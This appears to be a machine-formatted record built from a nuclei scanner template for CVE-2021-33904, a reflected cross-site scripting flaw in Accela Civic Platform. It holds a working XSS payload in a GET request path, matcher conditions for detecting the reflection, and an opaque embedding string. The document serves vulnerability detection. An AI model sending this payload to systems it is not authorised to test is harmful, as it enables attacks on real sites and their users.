# Slot: bfa79f3a922acfd6
## Domain
security/nuclei/medium

## Invariant
Accela Civic Platform <=21.1 - Cross-Site Scripting

## Context
tags: cve, cve2021, accela, xss, edb, packetstorm, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2021/CVE-2021-33904.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/security/hostSignon.do?hostSignOn=true&servProvCode=k3woq%22%5econfirm(document.domain)%5e%22a2pbrnzx5a9']

## Gate
- word part=header values=['text/html'] cond=or
- word part=body values=['"k3woq"^confirm(document.domain)^"a2pbrnzx5a9"', 'servProvCode'] cond=and
- status part=body values=[200] cond=or

## Embedding
4+UCBAj+9f35DwjyBAER/fsQFwoABQHh9Q763f7FEfMG/gsC9fINDw4F7gf/7v8O/gsJ+/0H/PoRDgAP/AvPIAgQ/Pz3/wIABRsQFAQAAOjv+QgBA/70GhsE9f4kDOr7E/Hmf+0J8PQS9urwCRIC7BbjDfP9AwMIEfQL8AAHBhH4FAIQ////Bf8EAvv1Awnv8hQHF/ntAx7vDekS+w/3AQT48ygIzvgc/AAD/QfqAvv6Bv8NAAP3GgL+8f8H/gD8+xX2Cv3wCuUaF/kO5/344f71AAMPCvT67hEdDOkX7ooEBAvk9Ar2APQjEfbV+QwS8v0HAvfzCA0MKAUH9QIGF9MMAw4dCA7v+fjfDPD+AADzBBHwCA4A6xEM+Q775fEXAQPlFgL/Kv/5BfnxA/oXBvwH9P8V+gEU///t8AQO/5wBA//99AfY6wf8D/3z/Qsg7w/5CPo8CfwG3Q32BeX9DQb+Bv0NFQDqEfH7/vbz/BX5B/fk/wwO/e4CAQ4GDhP9

## Metadata
- source: marked
- severity: medium
